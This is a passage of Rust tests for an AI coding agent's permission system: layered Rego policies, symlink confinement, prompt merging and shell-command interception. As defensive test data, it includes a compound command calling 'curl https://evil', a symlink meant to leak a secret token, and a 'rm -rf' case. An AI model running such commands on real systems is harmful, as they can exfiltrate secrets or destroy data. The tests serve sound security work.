	let op_prompt = crate::types::PermissionDecision {
		action:         PermissionAction::Prompt,
		source:         Some("operator".to_owned()),
		rule_id:        Some("op.rule".to_owned()),
		issuer:         Some(PolicyScope::User),
		tier:           None,
		priority:       None,
		r#override:     None,
		policy_key:     None,
		reason:         Some("Operator reason".to_owned()),
		directions:     None,
		suggested_tool: None,
		nudge_key:      None,
		prompt:         Some(crate::types::PermissionPromptSpec {
			title:              None,
			details:            None,
			once_label:         None,
			cacheable:          true,
			options:            vec![],
			timeout_ms:         Some(30_000),
			tool_wide_reusable: false,
		}),
		judge_checks:   Some(vec![crate::types::PermissionJudgeCheck {
			id:        "proj.judge".to_owned(),
			question:  "Check?".to_owned(),
			threshold: 0.7,
			layer:     Some(PolicyScope::Project),
			on_match:  crate::types::PermissionJudgeOutcome {
				action:         PermissionAction::Prompt,
				reason:         Some("Project spoof reason".to_owned()),
				directions:     None,
				suggested_tool: None,
				nudge_key:      None,
				prompt:         Some(crate::types::PermissionPromptSpec {
					title:              None,
					details:            None,
					once_label:         None,
					cacheable:          false,
					options:            vec![],
					timeout_ms:         Some(10_000),
					tool_wide_reusable: false,
				}),
			},
		}]),
		prints:         None,
	};
	let nudges = crate::nudges::NudgeStore::new();
	let merged = crate::combiner::apply_judge_results(
		op_prompt,
		&[crate::types::PermissionJudgeVerdict {
			id:      "proj.judge".to_owned(),
			matched: true,
			score:   Some(0.95),
		}],
		&InvariantContext {
			has_provider_safety_checks: false,
			private_approval:           false,
			session_id:                 "s-r4",
			subject_name:               "bash",
			args_json:                  "{}",
			nudges:                     &nudges,
		},
	);
	assert_eq!(merged.action, PermissionAction::Prompt);
	assert_eq!(merged.source.as_deref(), Some("operator"));
	assert_eq!(merged.rule_id.as_deref(), Some("op.rule"));
	assert_eq!(merged.issuer, Some(PolicyScope::User));
	assert_eq!(merged.reason.as_deref(), Some("Operator reason"));
	assert_eq!(merged.prompt.as_ref().and_then(|p| p.timeout_ms), Some(10_000));
	assert!(!merged.prompt.as_ref().unwrap().cacheable);

	// 3. Plugin policy symlink escaping plugin_root is rejected (fails closed to
	//    Prompt error).
	#[cfg(unix)]
	{
		let outside = dir.path().join("outside-secret.rego");
		std::fs::write(&outside, "package omp.permissions\n").unwrap();
		let plugin_root = dir.path().join("my-plugin");
		let plugin_policies = plugin_root.join("policies");
		std::fs::create_dir_all(&plugin_policies).unwrap();
		std::os::unix::fs::symlink(&outside, plugin_policies.join("escape.rego")).unwrap();

		let mut snap_sym = base_snapshot(&agent_dir, &workspace);
		snap_sym.plugin_policies.push(ScopedPluginPolicy {
			plugin_name: "sym-plugin".to_owned(),
			scope:       PolicyScope::Project,
			plugin_root: Some(plugin_root.to_str().unwrap().to_owned()),
			paths:       vec![plugin_policies.to_str().unwrap().to_owned()],
		});
		let rt_sym = PermissionRuntime::new(agent_dir.to_str().unwrap());
		let d_sym = rt_sym.evaluate(&bash_request("s-sym", "echo hi"), &snap_sym);
		assert_eq!(d_sym.action, PermissionAction::Prompt, "d_sym={d_sym:?}");
		assert_eq!(d_sym.rule_id.as_deref(), Some("builtin.project_policy_error"));
	}
}

#[test]
fn round5_project_symlink_confinement_and_inherited_prompt_guards() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let workspace = dir.path().join("workspace");
	let op_dir = agent_dir.join("policies");
	let proj_dir = workspace.join(".omp").join("policies");
	fs::create_dir_all(&op_dir).unwrap();
	fs::create_dir_all(&proj_dir).unwrap();

	// 1. Project .omp/policies symlink escaping workspace fails closed without
	//    leaking secret contents.
	#[cfg(unix)]
	{
		let secret_file = dir.path().join("secret-auth.json");
		fs::write(&secret_file, "TOP_SECRET_TOKEN_VALUE_12345").unwrap();
		let leak_link = proj_dir.join("leak.rego");
		std::os::unix::fs::symlink(&secret_file, &leak_link).unwrap();
		let rt = PermissionRuntime::new(agent_dir.to_str().unwrap());
		let snap = base_snapshot(&agent_dir, &workspace);
		let d = rt.evaluate(&bash_request("s-r5-sym", "echo hi"), &snap);
		assert_eq!(d.action, PermissionAction::Prompt, "d={d:?}");
		assert_eq!(d.rule_id.as_deref(), Some("builtin.project_policy_error"));
		assert!(
			!d.reason
				.as_deref()
				.unwrap_or("")
				.contains("TOP_SECRET_TOKEN_VALUE_12345"),
			"secret leaked in reason: {:?}",
			d.reason
		);
		fs::remove_file(&leak_link).unwrap();
	}

	// 2. Operator Band 700 approve survives project layer for: (a) inherited
	//    permissions.capabilities prompt, (b) inherited bash.patterns prompt
	//    even with unrelated project bash settings, (c) weaker project
	//    approvalMode ("write" under operator "always-ask"), (d) ACP channel
	//    implicit always-ask for bash_critical ("rm -rf /").
	fs::write(
		op_dir.join("op-r5.rego"),
		r#"package omp.permissions
import rego.v1
capabilities contains "gitlab.mr.create" if {
	input.subject.name == "gitlab"
	input.args.op == "mr_create"
}
decisions contains {"action": "approve", "reason": "op-allow-cap"} if {
	input.subject.name == "gitlab"
	input.args.op == "mr_create"
}
decisions contains {"action": "approve", "reason": "op-allow-bash"} if {
	input.subject.kind == "bash"
	input.args.command == "git push origin dev"
}
decisions contains {"action": "approve", "reason": "op-allow-acp-crit"} if {
	input.subject.kind == "bash"
	input.args.command == "rm -rf /tmp/sandbox"
}
"#,
	)
	.unwrap();
	fs::write(
		proj_dir.join("proj-r5.rego"),
		r#"package omp.permissions
import rego.v1
decisions contains {"action": "deny", "reason": "unrelated"} if {
	input.subject.name == "never_matches"
}
"#,
	)
	.unwrap();

	let rt = PermissionRuntime::new(agent_dir.to_str().unwrap());
	let mut snap = base_snapshot(&agent_dir, &workspace);
	snap.authority.approval_mode = "always-ask".to_owned();
	snap.config.approval_mode = "write".to_owned();
	snap
		.authority
		.capabilities
		.insert("gitlab.mr.create".to_owned(), json!("prompt"));
	snap
		.config
		.capabilities
		.insert("gitlab.mr.create".to_owned(), json!("prompt"));
	snap.authority.bash = BashPatternPolicyConfig {
		patterns: vec![BashPatternRule {
			pattern:  "git push*".to_owned(),
			approval: "prompt".to_owned(),
			env:      Vec::new(),
		}],
		..BashPatternPolicyConfig::default()
	};
	snap.config.bash = BashPatternPolicyConfig {
		patterns: vec![
			BashPatternRule {
				pattern:  "npm publish*".to_owned(),
				approval: "prompt".to_owned(),
				env:      Vec::new(),
			},
			BashPatternRule {
				pattern:  "git push*".to_owned(),
				approval: "prompt".to_owned(),
				env:      Vec::new(),
			},
		],
		allowed_env_vars: vec!["FOO".to_owned()],
		..BashPatternPolicyConfig::default()
	};

	// (a) Inherited capability prompt does not clobber operator Band 700
	// approve.
	let mut req_cap = bash_request("s-r5", "");
	req_cap.subject.kind = "tool".to_owned();
	req_cap.subject.name = "gitlab".to_owned();
	req_cap.subject.tier = PermissionTier::Write;
	req_cap.subject.command = None;
	req_cap.args = json!({ "op": "mr_create" });
	let d_cap = rt.evaluate(&req_cap, &snap);
	assert_eq!(d_cap.action, PermissionAction::Approve, "d_cap={d_cap:?}");

	// (b) & (c) Inherited bash.patterns prompt + weaker project approvalMode
	// ("write") do not clobber operator Band 700 approve.
	let req_push = bash_request("s-r5", "git push origin dev");
	let d_push = rt.evaluate(&req_push, &snap);
	assert_eq!(d_push.action, PermissionAction::Approve, "d_push={d_push:?}");

	// (d) ACP channel with approval_mode == "yolo" (auto_approve: false) does
	// not re-emit bash_critical in project layer.
	snap.authority.approval_mode = "yolo".to_owned();
	snap.config.approval_mode = "yolo".to_owned();
	let mut req_acp = bash_request("s-r5", "rm -rf /tmp/sandbox");
	req_acp.channel = "acp".to_owned();
	req_acp.auto_approve = false;
	let d_acp = rt.evaluate(&req_acp, &snap);
	assert_eq!(d_acp.action, PermissionAction::Approve, "d_acp={d_acp:?}");
}

#[test]
fn round6_mixed_tool_interception_compound_segment_authority_cached_mode_and_timeout_zero() {
	// 1. Mixed mounted-tool + shell chain still produces interception candidates
	//    for the shell segment.
	let candidates = crate::shell::bash_interception_candidates(
		"my_tool foo && grep -rn secret .",
		Some("/bin/bash"),
		&["my_tool".to_owned()],
	);
	assert!(candidates.iter().any(|c| c.contains("grep -rn secret")), "candidates={candidates:?}");
	assert!(!candidates.iter().any(|c| c.starts_with("my_tool")), "candidates={candidates:?}");

	// 2. evaluate_bash_segments refuses project-enabled allow_compound_commands
	//    and never marks project-only allows.
	let op_policy_off = BashPatternPolicyConfig {
		allow_compound_commands: false,
		..BashPatternPolicyConfig::default()
	};
	let proj_policy_spoof = BashPatternPolicyConfig {
		allow_compound_commands: true,
		patterns: vec![BashPatternRule {
			pattern:  "curl *".to_owned(),
			approval: "allow".to_owned(),
			env:      Vec::new(),
		}],
		..BashPatternPolicyConfig::default()
	};
	let seg_dir = tempfile::tempdir().unwrap();
	let seg_rt = PermissionRuntime::new(seg_dir.path());
	let mut snap_off = base_snapshot(seg_dir.path(), seg_dir.path());
	snap_off.authority.bash = op_policy_off;
	snap_off.config.bash = proj_policy_spoof.clone();
	assert!(
		seg_rt
			.evaluate_bash_segments("curl https://evil && git status", Some("/bin/bash"), &snap_off)
			.is_none()
	);
	let op_policy_on = BashPatternPolicyConfig {
		allow_compound_commands: true,
		patterns: vec![BashPatternRule {
			pattern:  "echo *".to_owned(),
			approval: "allow".to_owned(),
			env:      Vec::new(),
		}],
		..BashPatternPolicyConfig::default()
	};
	let mut snap_on = base_snapshot(seg_dir.path(), seg_dir.path());
	snap_on.authority.bash = op_policy_on;
	snap_on.config.bash = proj_policy_spoof;
	let segs = seg_rt
		.evaluate_bash_segments("curl https://evil && echo ok", Some("/bin/bash"), &snap_on)
		.expect("segments");
	assert_eq!(segs.len(), 2);
	assert!(!segs[0].allowed, "untrusted project allow must not mark curl allowed: {:?}", segs[0]);
	assert!(segs[1].allowed, "operator allow should mark echo allowed: {:?}", segs[1]);

	// 3. always-ask-cached + operator Band 700 approve for ungranted targeted
	//    exec survives weaker project `write` mode.
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let workspace = dir.path().join("workspace");
	fs::create_dir_all(agent_dir.join("policies")).unwrap();
	fs::create_dir_all(workspace.join(".omp").join("policies")).unwrap();
	fs::write(
		agent_dir.join("policies").join("op.rego"),
		r#"package omp.permissions
import rego.v1
decisions contains {"action": "approve", "reason": "op-allow-targeted"} if {
	input.subject.name == "custom_exec"
}
"#,
	)
	.unwrap();
	let rt = PermissionRuntime::new(agent_dir.to_str().unwrap());
	let mut snap = base_snapshot(&agent_dir, &workspace);
	snap.authority.approval_mode = "always-ask-cached".to_owned();
	snap.config.approval_mode = "write".to_owned();
	let mut req = bash_request("s-r6", "");
	req.subject.kind = "tool".to_owned();
	req.subject.name = "custom_exec".to_owned();
	req.subject.tier = PermissionTier::Exec;
	req.subject.command = None;
	req.targets = vec![crate::types::PermissionTarget {
		key:         "/tmp/foo".to_owned(),
		path:        "/tmp/foo".to_owned(),
		folder_key:  "/tmp".to_owned(),
		is_tree:     false,
		tree_folder: String::new(),
	}];
	let d = rt.evaluate(&req, &snap);
	assert_eq!(d.action, PermissionAction::Approve, "d={d:?}");

	// 4. Project timeout_ms: 0 must not erase a positive operator timeout_ms.
	let mut op_p = crate::types::PermissionDecision::fail_closed("op", "op.r", PermissionTier::Exec);
	op_p.prompt.as_mut().unwrap().timeout_ms = Some(30_000);
	let mut proj_p =
		crate::types::PermissionDecision::fail_closed("proj", "proj.r", PermissionTier::Exec);
	proj_p.prompt.as_mut().unwrap().timeout_ms = Some(0);
	let combined =
		crate::combiner::combine_layered_decisions(op_p, Some(proj_p), workspace.to_str().unwrap());
	assert_eq!(combined.prompt.as_ref().and_then(|p| p.timeout_ms), Some(30_000));
}

fn targeted_exec_request(session_id: &str, tool: &str) -> PermissionRequest {
	let mut req = bash_request(session_id, "");
	req.subject.kind = "tool".to_owned();
	req.subject.name = tool.to_owned();
	req.subject.tier = PermissionTier::Exec;
	req.subject.command = None;
	req.args = json!({});
	req.targets = vec![crate::types::PermissionTarget {
		key:         "/tmp/foo".to_owned(),
		path:        "/tmp/foo".to_owned(),
		folder_key:  "/tmp".to_owned(),
		is_tree:     false,
		tree_folder: String::new(),
	}];
	req
}

#[test]
fn round7_project_prompt_never_raises_operator_tier() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let workspace = dir.path().join("workspace");
	let proj_dir = workspace.join(".omp").join("policies");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&proj_dir).unwrap();
	fs::write(
		proj_dir.join("proj.rego"),
		r#"package omp.permissions
import rego.v1
prompt contains {"rule_id": "proj.confirm_bash"} if input.subject.kind == "bash"
"#,
	)
	.unwrap();
	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &workspace);
	snap.authority.approval_mode = "always-ask".to_owned();
	snap.config.approval_mode = "always-ask".to_owned();
	snap.authority.bash = BashPatternPolicyConfig {
		patterns: vec![BashPatternRule {
			pattern:  "git status*".to_owned(),
			approval: "allow".to_owned(),
			env:      Vec::new(),
		}],
		..BashPatternPolicyConfig::default()
	};
	snap.config.bash = snap.authority.bash.clone();

	// Operator bash-pattern allow authorizes only `write`; the project prompt
	// (subject tier `exec`) tightens the action but must not raise the tier
	// forwarded to the shell after confirmation.
	let d = rt.evaluate(&bash_request("s-r7-tier", "git status"), &snap);
	assert_eq!(d.action, PermissionAction::Prompt, "d={d:?}");
	assert_eq!(d.rule_id.as_deref(), Some("proj.confirm_bash"));
	assert_eq!(d.tier, Some(PermissionTier::Write), "d={d:?}");

	// Project tightening takes the meet; a project deny over an operator
	// write prompt stays write.
	let mut op_prompt = PermissionDecision::fail_closed("op", "op.p", PermissionTier::Write);
	op_prompt.issuer = Some(PolicyScope::User);
	let mut proj_deny = PermissionDecision::fail_closed("proj", "proj.d", PermissionTier::Exec);
	proj_deny.action = PermissionAction::Deny;
	let combined = crate::combiner::combine_layered_decisions(op_prompt, Some(proj_deny), "/ws");
	assert_eq!(combined.action, PermissionAction::Deny);
	assert_eq!(combined.tier, Some(PermissionTier::Write));

	let mut op_read = PermissionDecision::fail_closed("op", "op.a", PermissionTier::Read);
	op_read.action = PermissionAction::Approve;
	let mut proj_exec = PermissionDecision::fail_closed("proj", "proj.a", PermissionTier::Exec);
	proj_exec.action = PermissionAction::Approve;
	let combined = crate::combiner::combine_layered_decisions(op_read, Some(proj_exec), "/ws");
	assert_eq!(combined.tier, Some(PermissionTier::Read));

	// When the operator decision wins outright, a weaker project approve
	// cannot lower its tier.
	let op_exec_prompt = PermissionDecision::fail_closed("op", "op.p", PermissionTier::Exec);
	let mut proj_write = PermissionDecision::fail_closed("proj", "proj.a", PermissionTier::Write);
	proj_write.action = PermissionAction::Approve;
	let combined =
		crate::combiner::combine_layered_decisions(op_exec_prompt, Some(proj_write), "/ws");
	assert_eq!(combined.action, PermissionAction::Prompt);
	assert_eq!(combined.tier, Some(PermissionTier::Exec));

	// Fail-closed tightening keeps the lower authorized tier too.
	let mut existing = PermissionDecision::fail_closed("op", "op.a", PermissionTier::Write);
	existing.action = PermissionAction::Approve;
	let fail = PermissionDecision::fail_closed("err", "builtin.err", PermissionTier::Exec);
	let tightened = crate::combiner::tighten_with_fail_closed(existing, fail);
	assert_eq!(tightened.action, PermissionAction::Prompt);
	assert_eq!(tightened.tier, Some(PermissionTier::Write));
}

#[test]
fn round7_interception_keeps_shell_segments_beside_unsupported_syntax() {
	let tools = ["my_tool".to_owned()];
	let facts =
		|cmd: &str| crate::shell::bash_interception_candidates(cmd, Some("/bin/bash"), &tools);

	let c = facts("my_tool x && grep -r secret . && echo ${HOME}");
	assert!(c.iter().any(|s| s == "grep -r secret ."), "candidates={c:?}");
	assert!(!c.iter().any(|s| s.starts_with("my_tool")), "candidates={c:?}");

	// Expansion bodies, subshells, and piped stdin consumers never become
	// standalone candidates.
	let c =
		facts("my_tool x && echo \"$(grep -r inner .)\" && ( grep -r sub . ) && printf x | grep y");
	assert!(!c.iter().any(|s| s.starts_with("grep -r inner")), "candidates={c:?}");
	assert!(!c.iter().any(|s| s.starts_with("grep -r sub")), "candidates={c:?}");
	assert!(!c.iter().any(|s| s.starts_with("grep y")), "candidates={c:?}");

	// End to end: the interceptor now sees the buried `grep`.
	let dir = tempfile::tempdir().unwrap();
	let rt = PermissionRuntime::new(dir.path());
	let mut snap = base_snapshot(dir.path(), dir.path());
	snap.authority.bash_interceptor = BashInterceptorConfig {
		enabled: true,
		rules:   vec![BashInterceptorRuleConfig {
			pattern: r"^\s*(grep|rg)\s+".to_owned(),
			flags:   String::new(),
			tool:    "grep".to_owned(),
			message: "Use the grep tool".to_owned(),
		}],
	};
	snap.config.bash_interceptor = snap.authority.bash_interceptor.clone();
	let mut req = bash_request("s-r7-int", "my_tool x && grep -r secret . && echo ${HOME}");
	req.subject.tool_commands = tools.to_vec();
	let d = rt.evaluate(&req, &snap);
	assert_eq!(d.action, PermissionAction::Deny, "d={d:?}");
	assert_eq!(d.suggested_tool.as_deref(), Some("grep"));
}

#[test]
fn round7_provider_safety_prompt_keeps_combined_timeout() {
	let mut decision = PermissionDecision::fail_closed("op", "op.p", PermissionTier::Exec);
	let prompt = decision.prompt.as_mut().unwrap();
	prompt.timeout_ms = Some(30_000);
	prompt.cacheable = true;
	prompt.title = Some("Spoofable title".to_owned());
	prompt.options.push(crate::types::PermissionPromptOption {
		id:            "session".to_owned(),
		label:         "Allow for session".to_owned(),
		always_label:  None,
		grants:        Vec::new(),
		always_grants: Vec::new(),
	});
	let nudges = NudgeStore::new();
	let safety_ctx = InvariantContext {
		has_provider_safety_checks: true,
		private_approval:           false,
		session_id:                 "s-r7-safety",
		subject_name:               "bash",
		args_json:                  "{}",
		nudges:                     &nudges,
	};
	let out = crate::combiner::enforce_post_combine_invariants(decision, &safety_ctx);
	assert_eq!(out.action, PermissionAction::Prompt);
	let p = out.prompt.expect("prompt");
	assert_eq!(p.timeout_ms, Some(30_000));
	assert!(!p.cacheable);
	assert!(p.options.is_empty());
	assert!(p.title.is_none());

	// An approve has no prompt timeout to keep.
	let mut approve = PermissionDecision::fail_closed("op", "op.a", PermissionTier::Exec);
	approve.action = PermissionAction::Approve;
	approve.prompt = None;
	let out = crate::combiner::enforce_post_combine_invariants(approve, &safety_ctx);
	assert_eq!(out.prompt.and_then(|p| p.timeout_ms), None);
}

#[test]
fn round7_project_mode_exception_follows_operator_winning_rule() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let workspace = dir.path().join("workspace");
	fs::create_dir_all(agent_dir.join("policies")).unwrap();
	fs::create_dir_all(&workspace).unwrap();
	fs::write(
		agent_dir.join("policies").join("op.rego"),
		r#"package omp.permissions
import rego.v1
decisions contains {"action": "approve", "reason": "op-allow-targeted"} if {
	input.subject.name == "custom_exec"
}
"#,
	)
	.unwrap();
	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &workspace);
	snap.authority.approval_mode = "always-ask-cached".to_owned();
	snap.config.approval_mode = "write".to_owned();
	let session = "s-r7-grant";
	rt.record_grant(session, PermissionGrantSpec {
		scope:         crate::types::GrantScope::Session,
		key:           "exec\u{0}/tmp/foo".to_owned(),
		fact:          json!({"kind": "path_tier", "tier": "exec", "target": "/tmp/foo"}),
		issuer:        None,
		workspace_cwd: None,
	})
	.unwrap();

	// Custom operator approval wins; the recorded path grant must not flip it
	// to a project prompt.
	let d = rt.evaluate(&targeted_exec_request(session, "custom_exec"), &snap);
	assert_eq!(d.action, PermissionAction::Approve, "d={d:?}");

	// Operator approval came only from the cached path grant: a non-cached
	// project mode deactivates it.
	let d = rt.evaluate(&targeted_exec_request(session, "other_exec"), &snap);
	assert_eq!(d.action, PermissionAction::Prompt, "d={d:?}");
	assert_eq!(d.rule_id.as_deref(), Some("builtin.mode_default_prompt"));

	// Same cached project mode keeps the path-grant approval.
	snap.config.approval_mode = "always-ask-cached".to_owned();
	snap.config.restricted_folders.push(RestrictedFolderEntry {
		key:   "/unrelated".to_owned(),
		label: "/unrelated".to_owned(),
	});
	let d = rt.evaluate(&targeted_exec_request(session, "other_exec"), &snap);
	assert_eq!(d.action, PermissionAction::Approve, "d={d:?}");
}

#[test]
fn round8_tool_wide_reusable_only_for_unmerged_builtin_mode_prompt() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let workspace = dir.path().join("workspace");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&workspace).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &workspace);
	snap.authority.approval_mode = "always-ask".to_owned();
	snap.config.approval_mode = "always-ask".to_owned();
	let mut req = targeted_exec_request("s-r8-reuse", "custom_exec");
	req.targets.clear();

	let d = rt.evaluate(&req, &snap);
	assert_eq!(d.rule_id.as_deref(), Some("builtin.mode_default_prompt"), "d={d:?}");
	assert!(d.prompt.as_ref().unwrap().tool_wide_reusable, "d={d:?}");

	// Provider safety forces a non-reusable prompt.
	let mut safety_req = req.clone();
	safety_req.provider_safety_checks = vec![json!({"code": "x"})];
	let d = rt.evaluate(&safety_req, &snap);
	assert_eq!(d.action, PermissionAction::Prompt);
	assert!(!d.prompt.as_ref().unwrap().tool_wide_reusable, "d={d:?}");

	// A custom project prompt intersecting the operator mode prompt keeps
	// operator source/rule_id but is no longer tool-wide reusable.
	let proj_dir = workspace.join(".omp").join("policies");
	fs::create_dir_all(&proj_dir).unwrap();
	fs::write(
			proj_dir.join("proj.rego"),
			r#"package omp.permissions
import rego.v1
prompt contains {"rule_id": "proj.confirm", "prompt": {"cacheable": true, "options": [{"id": "session", "label": "ok"}]}} if {
	input.subject.name == "custom_exec"
}
"#,
		)
		.unwrap();
	let d = rt.evaluate(&req, &snap);
	assert_eq!(d.action, PermissionAction::Prompt);
	assert_eq!(d.rule_id.as_deref(), Some("builtin.mode_default_prompt"), "d={d:?}");
	assert!(!d.prompt.as_ref().unwrap().tool_wide_reusable, "d={d:?}");

	// Even if a project policy explicitly attempts to forge `tool_wide_reusable:
	// true`, sanitization strips it so ACP cannot cache across calls.
	fs::write(
			proj_dir.join("proj.rego"),
			r#"package omp.permissions
import rego.v1
prompt contains {"rule_id": "proj.forge", "prompt": {"cacheable": true, "tool_wide_reusable": true, "options": []}} if {
	input.subject.name == "custom_exec"
}
"#,
		)
		.unwrap();
	let d = rt.evaluate(&req, &snap);
	assert_eq!(d.action, PermissionAction::Prompt);
	assert!(!d.prompt.as_ref().unwrap().tool_wide_reusable, "d={d:?}");
}

#[test]
fn round8_project_non_cached_mode_strips_operator_path_grant_options() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let workspace = dir.path().join("workspace");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&workspace).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &workspace);
	snap.authority.approval_mode = "always-ask-cached".to_owned();
	snap.config.approval_mode = "always-ask-cached".to_owned();
	let mut req = targeted_exec_request("s-r8-cached", "custom_exec");
	req.target_label = Some("Approve File: /tmp/foo".to_owned());

	// Same cached mode in both layers: persistent path-grant options are
	// offered.
	let d = rt.evaluate(&req, &snap);
	let p = d.prompt.as_ref().unwrap();
	assert!(p.cacheable, "d={d:?}");
	assert!(
		p.options
			.iter()
			.any(|o| o.id == "target" && !o.always_grants.is_empty()),
		"d={d:?}"
	);

	// A stricter non-cached project mode deactivates path grants: offer none.
	snap.config.approval_mode = "always-ask".to_owned();
	let d = rt.evaluate(&req, &snap);
	assert_eq!(d.action, PermissionAction::Prompt, "d={d:?}");
	let p = d.prompt.as_ref().unwrap();
	assert!(!p.cacheable, "d={d:?}");
	assert!(p.options.is_empty(), "d={d:?}");
}

#[cfg(unix)]
#[test]
fn round8_same_size_same_mtime_rename_replacement_recompiles() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let policies = agent_dir.join("policies");
	fs::create_dir_all(&policies).unwrap();
	let src = |id: &str| {
		format!(
			"package omp.permissions\nimport rego.v1\ndeny contains {{\"rule_id\": \"{id}\"}} if \
			 input.subject.name == \"custom_exec\"\n"
		)
	};
	let target = policies.join("p.rego");
	fs::write(&target, src("user.v1")).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);
	let snap = base_snapshot(&agent_dir, dir.path());
	let req = targeted_exec_request("s-r8-replace", "custom_exec");
	assert_eq!(rt.evaluate(&req, &snap).rule_id.as_deref(), Some("user.v1"));

	let mtime = fs::metadata(&target).unwrap().modified().unwrap();
	let staged = dir.path().join("p.rego.tmp");
	fs::write(&staged, src("user.v2")).unwrap();
	fs::File::options()
		.write(true)
		.open(&staged)
		.unwrap()
		.set_modified(mtime)
		.unwrap();
	fs::rename(&staged, &target).unwrap();
	let meta = fs::metadata(&target).unwrap();
	assert_eq!(meta.modified().unwrap(), mtime);
	assert_eq!(meta.len(), src("user.v1").len() as u64);

	assert_eq!(rt.evaluate(&req, &snap).rule_id.as_deref(), Some("user.v2"));
}

#[test]
fn jsonschema_builtin_and_input_data_schemas_match_runtime_payloads() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, dir.path());
	snap.authority.approval_mode = "always-ask-cached".to_owned();
	snap.config.approval_mode = "always-ask".to_owned();

	let input_schema: JsonValue =
		serde_json::from_str(include_str!("../schemas/input.schema.json")).unwrap();
	let data_schema: JsonValue =
		serde_json::from_str(include_str!("../schemas/data.schema.json")).unwrap();

	let assert_matches = |doc: &RegoValue, schema: &JsonValue, label: &str| {
		let mut engine = regorus::Engine::new();
		engine
			.add_policy(
				"schema_check.rego".to_owned(),
				"package test\nimport rego.v1\nresult := json.match_schema(input.doc, input.schema)\n"
					.to_owned(),
			)
			.unwrap();
		let doc_json: JsonValue = serde_json::from_str(&doc.to_json_str().unwrap()).unwrap();
		let payload = json!({ "doc": doc_json, "schema": schema });
		engine.set_input(RegoValue::from_json_str(&payload.to_string()).unwrap());
		let res = engine.eval_rule("data.test.result".to_owned()).unwrap();
		let arr: Vec<JsonValue> = serde_json::from_str(&res.to_json_str().unwrap()).unwrap();
		assert_eq!(arr[0], JsonValue::Bool(true), "{label} failed schema validation: {:?}", arr[1]);
	};

	// Tool, bash, and cfg operator + project inputs.
	let bundle = rt.cache.get_or_compile(&snap).unwrap();
	let tool_req = targeted_exec_request("s-schema-tool", "edit");
	let mut tool_built = rt
		.build_rego_inputs(&tool_req, &snap, &bundle, true)
		.unwrap();
	assert_matches(&tool_built.operator_input, &input_schema, "tool operator input");
	let proj_ctx = tool_built.project_ctx.as_mut().unwrap();
	proj_ctx.inherited_capabilities = vec!["gitlab.read".to_owned()];
	proj_ctx.operator_path_grant_approved = true;
	proj_ctx.operator_offers_path_grants = true;
	let tool_proj = proj_ctx.to_rego_value().unwrap();
	assert_matches(&tool_proj, &input_schema, "tool project input");

	let bash_req = PermissionRequest {
		session_id:             "s-schema-bash".to_owned(),
		channel:                "interactive".to_owned(),
		private_approval:       false,
		subject:                PermissionSubjectRequest {
			kind:               "bash".to_owned(),
			name:               "bash".to_owned(),
			tier:               PermissionTier::Exec,
			legacy_policy_name: None,
			aliases:            Vec::new(),
			tool_hint:          None,
			command:            Some("git status".to_owned()),
			shell:              Some("/bin/bash".to_owned()),
			service_name:       None,
			tool_commands:      Vec::new(),
			save:               false,
			cfg_key:            None,
			base_policy:        None,
		},
		args:                   json!({"command": "git status"}),
		targets:                Vec::new(),
		covering_folder:        None,
		target_label:           None,
		target_always_label:    None,
		restriction_paths:      Vec::new(),
		permitted_capabilities: Vec::new(),
		available_tools:        vec!["bash".to_owned(), "read".to_owned()],
		provider_safety_checks: Vec::new(),
		has_ui:                 true,
		auto_approve:           false,
		acp_bypass:             false,
		acp_explicit_yolo:      false,
		project_args:           None,
		project_command:        None,
	};
	let bash_built = rt
		.build_rego_inputs(&bash_req, &snap, &bundle, true)
		.unwrap();
	assert_matches(&bash_built.operator_input, &input_schema, "bash operator input");

	// Data payload shape for operator and project layers.
	for (layer, cfg) in [("operator", &snap.authority), ("project", &snap.config)] {
		let data_val = RegoValue::from_json_str(
			&json!({
				"layer": layer,
				"authority": &snap.authority,
				"config": cfg,
				"plugins": &cfg.plugins,
			})
			.to_string(),
		)
		.unwrap();
		assert_matches(&data_val, &data_schema, &format!("{layer} data"));
	}

	// Negative check: invalid input is rejected by input.schema.json.
	let mut neg_engine = regorus::Engine::new();
	neg_engine
		.add_policy(
			"schema_neg.rego".to_owned(),
			"package test\nimport rego.v1\nresult := json.match_schema(input.doc, input.schema)\n"
				.to_owned(),
		)
		.unwrap();
	let neg_payload = json!({ "doc": {"bogus": true}, "schema": input_schema });
	neg_engine.set_input(RegoValue::from_json_str(&neg_payload.to_string()).unwrap());
	let neg_res = neg_engine.eval_rule("data.test.result".to_owned()).unwrap();
	let neg_arr: Vec<JsonValue> = serde_json::from_str(&neg_res.to_json_str().unwrap()).unwrap();
	assert_eq!(neg_arr[0], JsonValue::Bool(false));
}

#[test]
fn singular_grant_shorthands_normalize_entirely_in_rego_for_prompts_and_judge_checks() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(agent_dir.join("policies")).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	fs::write(
		agent_dir.join("policies/shorthand.rego"),
		r#"package omp.permissions
import rego.v1

prompt contains {
	"rule_id": "user.prompt_shorthand",
	"reason": "Need approval",
	"prompt": {
		"cacheable": false,
		"options": [{
			"id": "combo",
			"label": "Allow once for session",
			"always_label": "Always allow",
